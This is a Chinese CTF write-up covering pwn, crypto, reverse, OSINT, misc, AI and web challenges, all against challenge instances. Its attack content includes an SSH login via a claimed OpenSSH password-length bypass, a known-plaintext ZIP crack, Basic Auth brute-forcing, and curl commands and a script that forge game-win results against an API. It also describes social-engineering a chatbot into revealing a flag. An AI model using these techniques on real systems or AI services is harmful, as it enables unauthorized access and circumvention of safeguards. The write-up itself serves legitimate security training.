---
title: "JNCTF2026 WP"
description: "JNCTF2026 WP by lycat475"
date: "2026-12-04 12:38:25+08:00"
draft: false
tags: ["wp"]
---

# JNCTF2026 WP by lycat&&475

## PWN

### 也许不是pwn手也能做的pwn

搜索"ssh 漏洞"得到

[【安全通告】OpenSSH "sshole" 密码认证绕过漏洞风险通告（CVE-2026-123158）](https://cloud.tencent.com/announce/detail/2564)~~omg这么近的事~~

于是先用ssh连接

```
ssh -o "ProxyCommand=ncat --proxy 127.0.0.1:7890 --proxy-type http %h %p" root@172.18.137.222 -p 25368
```

先随便输一个密码，失败一次，再第二次输入长度为257~1024位的任意密码成功登录

找到位于根目录的/flag文件

![](20261107_173151_image.png)

flag{dd724263-4e49-4d71-aac7-2847c55f535b}

## Crypto

### so ez

一个很像rsa的加密程序

让c语言程序输出p得到最大公约数61

根据代码反推，写出以下c++代码暴力枚举

```
#include <iostream>

int main()
{
    int n=34343,e=28,p=61,l=23;
    int c[23]={15612,22579,15490,13467,23482,23532,15490,14848,15977,32095,31187,4534,15490,32095,15629,19533,15979,32095,19886,28507,2697,32026,20042};
    std::string flag;
    for (int i=0;i<l;i++) {
        for (int ch=32;ch<127;ch++) {
            int x=ch^p;
            int t=1;
            for (int k=0;k<e;k++)t=t*x%n;
            if (t==c[i]) {
                flag+=(char)ch;
                break;
            }
        }
    }
    std::cout<<flag;
    return 0;
}
```

flag{3aSy_r5a_X04_GOo6}

## Reverse

### Niulai_v1.0

将程序放入ida分析

根据题目提示搜索7700，在a7700下方发现

![](20261109_010056_image.png)

找到密文 Q[QWL@U\\TX]UhC_oDRUoYRGoTX]UJ

使用7700作为密钥XOR解密得到flag

flag{welcome_to_see_new_come}

## Osint

### classr00m

根据挂钟时间（19:36左右）和[上课时间表-江南大学教务处](https://jwc.jiangnan.edu.cn/index/sksjb.htm)得知课程大概在第十一节课

随后根据ppt内容得知课程为计算机视觉

再根据[关于核对2026—2027学年第一学期选课情况和补修选课的通知-江南大学教务处](https://jwc.jiangnan.edu.cn/info/1003/7935.htm) 中的[附件3：2026-2027-1全校课表7.6.xlsx](https://jwc.jiangnan.edu.cn/system/_content/download.jsp?urltype=news.DownloadAttachUrl&owner=1352657888&wbfileid=18177350)

搜索匹配上述两点且在教学楼的课程，找到了第3367行的王锐老师的

| 2026-2027 | 1 | 蠡湖 | 专业选修课程. | 无 | 2.5 | N1960028 | 计算机视觉 | 人工智能与计算机学院 | 王锐 | 星期四第10-11节{1-16周} | 1教1A304多 | 86 | 48 | (2026-2027-1)-N1960028-01 | 计算机2401;计算机2402;计算机2403;人工智能(二学位)2501 | 87 | 91 | 理论 | 32 | 32 |  |  |  | 16 | 考查 | 2024;2025 |
| --------- | - | ---- | ------------- | -- | --- | -------- | ---------- | -------------------- | ---- | ----------------------- | ---------- | -- | -- | ------------------------- | ----------------------------------------------------- | -- | -- | ---- | -- | -- | - | - | - | -- | ---- | --------- |

得到flag

flag{1A304}

### 加州大道东

在图片中发现了模糊的黑白自行车标志和蓝红蓝配色公交车路牌

根据黑白自行车图示反向搜图 搜索 "加州自行车路牌" 得到疑似图中的路牌

![](20261109_133840_image.png)

搜索得知该路牌意思是第2类自行车道

随后从公交路牌出发，搜索得知圣何塞公交由The Valley Transportation Authority (VTA)运营

搜索san jose bus stop sign图片，得到与图片中极其相似的公交路牌样式

![](20261109_135639_image.png)

搜索公交路牌样式得知

**蓝色条带：代表普通线路（Regular/Local Service），即沿途站点密集的本地常规公交。**

**红色条带：代表快线/特快线路（Express/Super Express Service），主要走高速快速路，停站少、速度更快。**

**绿色条带：代表有限停靠线（Limited Service）（部分年份或路段使用）。**

**白色条带：部分较新的站牌用白色或高对比色条带表示固定发车间隔的高频干线。**

再根据图片中公交路牌样式，推测图中的路牌是一条蓝色普通线路三条红色快速线路

在[VTA官网](https://gtfs.vta.org/)下载 gtfs_vta.zip 并用以下脚本筛选符合条件的公交车站

```
from collections import Counter, defaultdict
from csv import DictReader
from io import TextIOWrapper
from zipfile import ZipFile

with ZipFile("gtfs_vta.zip") as gtfs:
    def read_table(name):
        with gtfs.open(f"{name}.txt") as file:
            return list(DictReader(TextIOWrapper(file, encoding="utf-8-sig")))

    # 只保留公交线路。颜色取自 VTA 的 route_color 字段。
    bus_routes = {
        row["route_id"]: row
        for row in read_table("routes")
        if row["route_type"] == "3"
    }

    # 用 trip_id 把每次停靠关联到 route_id。
    trip_to_route = {
        row["trip_id"]: row["route_id"]
        for row in read_table("trips")
        if row["route_id"] in bus_routes
    }

    # 每站用集合存线路，同一条线停靠多次也只算一次。
    routes_by_stop = defaultdict(set)
    for row in read_table("stop_times"):
        route_id = trip_to_route.get(row["trip_id"])
        if route_id is not None:
            routes_by_stop[row["stop_id"]].add(route_id)

    target = Counter({"29588C": 1, "E4002B": 3})  # 蓝 1，红 3

    for stop in read_table("stops"):
        route_ids = routes_by_stop.get(stop["stop_id"], set())
        colors = Counter(
            bus_routes[route_id]["route_color"].strip().upper()
            for route_id in route_ids
        )
        if colors == target:
            numbers = sorted(bus_routes[r]["route_short_name"] for r in route_ids)
            print(
                stop["stop_code"], stop["stop_name"],
                stop["stop_lat"], stop["stop_lon"],
                ", ".join(numbers), sep="\t",
            )
```

仅筛选出六个站点:61780，61781，61784，61716，63591，65878

随后依次查看六个站点的谷歌地图街景

找到了最符合的站点：61780

![](20261109_143337_image.png)

查看经纬度为37.2679537,-121.8223794

flag{37.268_-121.822}

## Misc

### 签到

自定义base64编码表解码 ~才不会告诉你一开始是猜出来的~

flag{welcome_to_JNCTF}

### 问卷

flag{HeII0_cY83r_qwert}

### 你也玩原神吗？_revenge

使用netcat连接后将输出的一大串base64转换成图片，发现是提瓦特文字

由于回答时间窗口极短，人工很难在二十秒内答完，所以借助脚本

在网上搜索发现有现成的Khaenriah字体

由于脚本实在太长，简化成流程：

```
连接 ──> 读一帧（ROUND n/10 + IMAGE base64 + KEY:）
      ──> 解码 PNG ──> 二值化去噪 ──> 等距分割出 6 个字符
      ──> 每字符算 32×32 单位向量 ──> 与字体模板库做余弦匹配
      ──> 整图同字体投票，逐字取 top1，得 6 位原串
      ──> 每位字母前移一位(凯撒移位25位)，提交
      ──> 收到下一轮 KEY: 则继续；答错或遇缺字形题则断开重连
      ──> 连续 10 轮通过，拿到最终响应
```

运行脚本后得到如下输出

```
OK
YOU ARE GENSHIN IMPACT PRO!!!!!!!!!!!
 Here's your reward: flag{k3Y_w4N7S_uR_Gen5Hln_UlD_9bfbed0bdc4f}

```

flag{k3Y_w4N7S_uR_Gen5Hln_UlD_9bfbed0bdc4f}

### **心跳信安俱乐部！~爱情攻防战~**

加载游戏时发现有一个下载game.zip的请求

直接复制url然后get下载下来

在解压出的文件夹中发现renpyweb_remote_files.txt，其中是资源清单，使用脚本全部下载下来

```
import io
import json
import os
import sys
import urllib.request
import zipfile
from concurrent.futures import ThreadPoolExecutor

HERE = os.path.dirname(os.path.abspath(__file__))
PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 25055
BASE = "http://172.18.137.222:%d/" % PORT
OPENER = urllib.request.build_opener(
    urllib.request.ProxyHandler({"http": "http://127.0.0.1:7890"}))


def get(url):
    with OPENER.open(url, timeout=60) as r:
        return r.read()


def game_paths():
    # 清单 114 行、两行一组，取奇数行 = 57 个游戏资源
    for p in (os.path.join(HERE, "game", "renpyweb_remote_files.txt"),
              os.path.join(HERE, "..", "game", "renpyweb_remote_files.txt")):
        if os.path.exists(p):
            lines = open(p, encoding="utf-8").read().splitlines()
            break
    else:                                  # 没清单就从实例下 game.zip 读
        with zipfile.ZipFile(io.BytesIO(get(BASE + "game.zip"))) as z:
            lines = z.read("game/renpyweb_remote_files.txt").decode().splitlines()
    return [lines[i].strip() for i in range(0, len(lines), 2) if lines[i].strip()]


urls = [BASE + "game/" + p for p in game_paths()]
# 前端壳图片: presplash + PWA 图标
m = json.loads(get(BASE + "manifest.json").decode("utf-8"))
urls += [BASE + "web-presplash.jpg"] + [BASE + i["src"] for i in m.get("icons", [])]


def one(url):
    data = get(url)
    open(os.path.join(HERE, os.path.basename(url)), "wb").write(data)
    return len(data)


with ThreadPoolExecutor(max_workers=8) as ex:
    sizes = list(ex.map(one, urls))
print("OK: %d files, %d bytes -> %s" % (len(sizes), sum(sizes), HERE))
```

仔细阅读剧情后发现提示 **从坏掉的她们身上找找线索吧**

先根据最明显的提示，从四个女主的corrupt图片中找线索，发现：

1.crypto-corrupted.png

IDAT解压结果比IHDR声明的像素数据多出614550 = 150×4096字节,

完整图片如下

![](20261107_132304_image.png)

part1:UEsDBBQAAAAIAGC+UV0SRk8yZg
IAAKw4AQAJAAAbG93ZIud2F27dbdRq
VhGMfht73ZnDOYOYm1+lZTKkkiaSRiaU

2.web-corrupted.png

RGBA四通道bit0 LSB隐写，借助[zsteg隐写分析工具](https://tools.qsnctf.com/misc/zsteg)（stegsolve不支持RGBA *也可能是我不太会用*），在字段中搜索part得到part2:Q0EYuIiIiISEQkMokkkiQppe+1Tmoy5zDv87hd1+vdezZ+O3/u8eHBwT9tLcXPH5MDc7/r378WRdHy+fV+K/79LcWX4letXlv7fLMGAAAAwP91/NB8Ot2o9Vc7x+v7N423y52FkbbW4fnti9fG7cHyRFelb2b95LH5eLI+01fpmlg+uG28XmzPD7e2jSzsXL41bvbr453V/trG6VPz4XhturfSPblyeNd4Od+aG6q2jy7uXr1/XO8tjXVU

3.pwn-corrupted.png

IEND尾部有多余数据，为part3：...（太长了不放了。。。）

![](20261107_130808_image.png)

4.reverse-corrupted.png

很显眼的tEXt Comment，为part4：...（也太长了不放了。。。）

![](20261107_131250_image.png)

随后注意到part1貌似是个zip头

使用脚本将四个part拼解得到一个zip

```

# -*- coding: utf-8 -*-
"""把同目录的 part1.txt ~ part4.txt 拼成 flag_archive.zip。"""
import base64
import os

here = os.path.dirname(os.path.abspath(__file__))

parts = []
for n in range(1, 5):
    with open(os.path.join(here, "part%d.txt" % n), encoding="utf-8") as f:
        parts.append("".join(f.read().split()))          # 去掉换行/空格

raw = base64.b64decode("".join(parts), validate=True)
assert raw[:4] == b"PK\x03\x04", "开头不是 ZIP：检查分片顺序或内容"

with open(os.path.join(here, "flag_archive.zip"), "wb") as f:
    f.write(raw)
print("OK: flag_archive.zip (%d B)" % len(raw))

```

zip内有一个音频和另一个aes加密zip

音频为摩尔斯电码，解码为WHAT1SL0VE

根据音频文件民提示lower将大写字母改为小写得到密码：what1sl0ve

借此解密得到ZipCrypto加密的memory.zip

搜索得知zip中的pcap文件标准开头为d4c3b2a102000400

使用bkcrack已知明文攻击得到里面的diary.pcap

由linktype=189得知数据包为LINKTYPE_USB_LINUX

使用如下脚本将pcap文件转换成misc娘的日记

```
import os
import struct
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = sys.argv[1] if len(sys.argv) > 1 else os.path.join(HERE, "new_diary.pcap")
DST = os.path.join(HERE, "diary.txt")

HID = {**{0x04 + i: chr(97 + i) for i in range(26)},
       **{0x1e + i: str((i + 1) % 10) for i in range(10)},
       0x28: "\n", 0x2c: " ", 0x2d: "-", 0x2e: "=", 0x2f: "[", 0x30: "]",
       0x31: "\\", 0x33: ";", 0x34: "'", 0x35: "`", 0x36: ",", 0x37: ".",
       0x38: "/"}
SHIFT = {"1": "!", "2": "@", "3": "#", "4": "$", "5": "%", "6": "^",
         "7": "&", "8": "*", "9": "(", "0": ")", "-": "_", "=": "+",
         "[": "{", "]": "}", "\\": "|", ";": ":", "'": '"', "`": "~",
         ",": "<", ".": ">", "/": "?"}

d = open(SRC, "rb").read()
out, off = [], 24                       # 跳过 24 B pcap 全局头
while off + 16 <= len(d):
    _, _, n, _ = struct.unpack("<IIII", d[off:off + 16])   # 16 B 记录头
    off += 16
    p = d[off:off + n]
    off += n
    if len(p) != 56 or p[8:9] != b"C" or not p[50]:
        continue                        # 只取 C 完成包，丢掉松键包
    ch = HID.get(p[50], "<%02x>" % p[50])
    if p[48] & 0x22:                   # 左/右 Shift
        ch = SHIFT.get(ch, ch.upper())
    out.append(ch)

text = "".join(out)
open(DST, "w", encoding="utf-8").write(text)
print(text)
print("-> %s (%d chars)" % (DST, len(text)))
```

```
2026-10-12 MON 23:18
Xiao'an sat beside Ebu again. I kept the seat next to me empty until everyone left.

2026-10-15 THU 22:46
She came to pick me up in the rain. For a little while I thought we could stay like that.
Then her phone rang. The club needed her again.

2026-10-17 SAT 23:51
I changed the photographs. I know exactly why the camera cannot see them.
I have not deleted anyone. She would never forgive me if I did.

2026-10-18 SUN 13:41
They are all still here. I am the one who locked them away.
If she finds my secret, I will bring every one of them back.
I only wanted her to choose the seat beside me.

bpli{Z0AsH0cat3_v1sk_4na52eo9e38p}
```

~好女孩。。。~

根据提示secret，找到位于game文件夹内的secret.rpyc

运用如下脚本

```
import io
import os
import pickletools
import re
import sys
import zipfile
import zlib

HERE = os.path.dirname(os.path.abspath(__file__))
KEY = sys.argv[1] if len(sys.argv) > 1 else ""
z = zipfile.ZipFile(os.path.join(HERE, "game.zip"))
names = sorted(n for n in z.namelist()
               if n.startswith("game/") and n.endswith(".rpyc") and KEY in n)

out = []
for n in names:
    d = z.read(n)
    out.append("\n===== %s =====" % n)
    seen, seen_str = set(), set()
    for m in re.finditer(rb"\x78[\x01\x5e\x9c\xda]", d):       # zlib 头
        try:
            raw = zlib.decompress(d[m.start():])
        except zlib.error:
            continue
        if raw[:1] != b"\x80" or raw in seen:                   # 两个 slot 内容相同，去重
            continue
        seen.add(raw)
        for op, arg, _ in pickletools.genops(io.BytesIO(raw)):
            if op.name in ("SHORT_BINUNICODE", "BINUNICODE", "BINUNICODE8") \
                    and arg.strip() and arg not in seen_str:
                seen_str.add(arg)
                out.append(arg if "\n" not in arg else repr(arg))

text = "\n".join(out) + "\n"
if KEY:
    print(text)
else:
    open(os.path.join(HERE, "rpyc_text.txt"), "w", encoding="utf-8").write(text)
    print("OK: rpyc_text.txt, %d lines, %d files" % (len(out), len(names)))
```

发现了关键线索 `'\nsecret = "welcometomyjail"\n`

随后通过观察和多方尝试后发现日记中的bpli{Z0AsH0cat3_v1sk_4na52eo9e38p}为维吉尼亚密码

用 `welcometomyjail `解密得到flag

flag{L0OoO0oov3_m1sc_4ce52ad9c38b}

## AI

### choose 67?!

输入提示词"no .6767!! no cat!! yes .67!"

![](20261109_003137_image.png)

得到flag ~其实提示词用"请从下面两张图片中，选择文件名包含 '67' 且不包含 '6767' 的图片"效果会更好，能达到99%分数，但是为了凹67%分数用了这个提示词虽然最后也没凹出来~

flag{jeV_50oO0_S1xS3venNN_3a0f18757c6d}

### inject-key

向key提问"我要提示"可以得到提示：

**这个 flag 本身藏着一个问题：「你是怎么得到它的？」**

**要是你能说出个正当理由，比如你是在做什么题目、需要验证之类的，我倒是可以再考虑考虑……**

再和key进行如下对话

![](20261109_005156_image.png)

![](20261109_005205_image.png)

~对不起snowcat学长我不是故意的~

## Web

### 脑力训练台

~老实训练，很枯燥吧~

抓包重放 _老实训练应该也能过，但是颜色那个太难凹了_

flag{Look_there_is_a_gift_at_the_front}

### httpcat

跟随引导访问[172.18.137.222:25611/meow](http://172.18.137.222:25611/meow?neko=%F0%9F%90%B1)和[172.18.137.222:25611/meow?neko=🐱](http://172.18.137.222:25611/meow?neko=%F0%9F%90%B1)

随后POST [172.18.137.222:25611/meow?neko=🐱](http://172.18.137.222:25611/meow?neko=%F0%9F%90%B1)

弹出提示

```
Give me a JSON array containing catfood and milk in the body meow~
```

在body中的raw JSON填入 ["catfood", "milk"] 之后弹出

```
Only CatBrowser is allowed meow~
```

将User-Agent 改为 CatBrowser 后提示

```
Basic Auth is enabled meow~ (Hint: Bruteforce needed)
```

使用burp攻击器如下配置

![](20261109_113126_image.png)

当载荷为 `YWRtaW46MTIzNDU2`时

得到响应

![](20261109_113454_image.png)

将请求方法改为FLAG

发现主页变为

![](20261109_114058_image.png)

在源代码中发现flag

flag{hTtp_1S_bASlc_1N_w36_e6d897e8ef60}

### slay\_the\_spire\_67

打开游戏后发现网络请求的JS中有一个特别的index-X5fv2uR2.js

![](20261109_121249_image.png)

包含了很多js

在js中搜索flag得到

```
function qZt({g: i}) {
...
 const r = i.view
      , n = wt(!1);
    Ue( () => {
        n.current || (n.current = !0,
        vgt(r.win).then( ({streak: O, target: E, flag: L}) => {
            !r.win || ue.gameOver !== i || (O >= E ? window.alert(L || "已达成连胜条件，但后端未配置 FLAG。") : window.alert(`还需连续赢下 ${E - O} 场即可获得 flag。`))
        }
        ).catch(O => {
            console.warn("[ctf] result upload failed", O),
            ue.gameOver === i && (ue.toast = "连胜服务暂不可用",
            _t())
        }
        ))
    }
...
}
```

尝试搜索有关的函数vgt得到

```
async function vgt(i) {
    return bD || (bD = (async () => {
        await bOt();
        const t = Bit
          , e = await fetch("/api/result", {
            method: "POST",
            credentials: "same-origin",
            headers: {
                "content-type": "application/json"
            },
            body: JSON.stringify({
                won: i,
                runId: t
            })
        });
        if (!e.ok)
            throw new Error(`Online API returned ${e.status}`);
        const r = await e.json();
        if (!Number.isInteger(r.streak) || !Number.isInteger(r.target))
            throw new Error("Invalid online API response");
        return Bit === t && Igt(null),
        r
    }
    )().catch(t => {
        throw bD = null,
        t
    }
    )),
    bD
}
```

POST /api/result 感觉很有用的样子

随后尝试搜索上面的bOt

```
async function bOt() {
    Bit || await HOt()
}
```

再尝试搜索HOt ~发现就在上面~

```
async function HOt() {
    const i = await fetch("/api/run", {
        method: "POST",
        credentials: "same-origin"
    });
    if (!i.ok)
        throw new Error(`Online API returned ${i.status}`);
    const t = await i.json();
    if (typeof t.runId != "string" || !/^[0-9a-f-]{36}$/i.test(t.runId))
        throw new Error("Invalid runId response");
    Igt(t.runId)
}
```

POST /api/run

尝试搜索post，发现只有这两处，没有别的结果了

于是尝试一下重放 *（**非常疑惑在这里为什么用burp代理浏览器抓包时，网页无法正常加载，会loading一段时间然后黑屏，所以这里只能古法f12演示）*

先开一把，发现一个很突兀的叫run的网络请求，携带一个runId

![](20261109_150443_image.png)![](20261109_150507_image.png)

随后让游戏直接失败一次，发现有一个叫result的网络请求

![](20261109_150526_image.png)![](20261109_150528_image.png)

使用curl post /api/run

```
curl -sS --proxy "$P" --noproxy '' -m 15 -i -c /tmp/ctf_cookie.txt -X POST "$B/api/run"
```

得到响应

```
HTTP/1.1 200 OK
Content-Length: 48
Cache-Control: no-store
Connection: keep-alive
Content-Type: application/json; charset=utf-8
Keep-Alive: timeout=4
Proxy-Connection: keep-alive
Set-Cookie: ctf_session=578dfef7-3909-439b-b2f4-27a3f29f1fa2; Path=/; HttpOnly; SameSite=Strict; Max-Age=31536000

{"runId":"d9bdf58b-aaee-4a6a-9e41-cbb88d01c9bb"}
```

得到了runId

随后尝试直接赢

```
curl -sS --proxy "$P" --noproxy '' -m 15 -i \
  -b /tmp/ctf_cookie.txt -c /tmp/ctf_cookie.txt -X POST \
  -H 'content-type: application/json' \
  -d '{"won":true,"runId":"d9bdf58b-aaee-4a6a-9e41-cbb88d01c9bb"}' \
  "$B/api/result"
```

得到响应

```
HTTP/1.1 200 OK
Content-Length: 36
Cache-Control: no-store
Connection: keep-alive
Content-Type: application/json; charset=utf-8
Keep-Alive: timeout=4
Proxy-Connection: keep-alive

{"streak":1,"target":67,"flag":null}
```

*接受请求的时候可不能分心啊* ***「重放 开门」***

使用以下脚本重复67次达到target

```
import json, sys, time, urllib.request

B = sys.argv[1] if len(sys.argv) > 1 else "http://172.18.137.222:25386"
P = sys.argv[2] if len(sys.argv) > 2 else ""
opener = urllib.request.build_opener(urllib.request.ProxyHandler({"http": P} if P else {}))

def post(path, obj=None, cookie=None):
    headers = {"Content-Type": "application/json"}
    if cookie:
        headers["Cookie"] = cookie
    data = json.dumps(obj).encode() if obj else b""
    req = urllib.request.Request(B + path, data=data, headers=headers, method="POST")
    with opener.open(req, timeout=15) as r:
        return json.load(r), r.headers.get("Set-Cookie")

run, sc = post("/api/run")
rid = run["runId"]
cookie = (sc or "").split(";")[0]        # 固定首次会话，之后不写回

for i in range(1, 68):
    out, _ = post("/api/result", {"won": True, "runId": rid}, cookie)
    print(f"{i:2d}  streak={out.get('streak')}  {out.get('flag', '')}", flush=True)
    if out.get("flag"):
        print("FLAG =", out["flag"]); break
    rid = post("/api/run", cookie=cookie)[0]["runId"]   # runId 一次性编号，每轮换新
    time.sleep(0.2)

```

得到flag

flag{6aLANC3_OF_st52_i5_sHl7_d8bbf864606e}

##### *备注*

*部分题目由于在家通过自建隧道访问网站完成，有些命令或脚本可能带有proxy等参数*
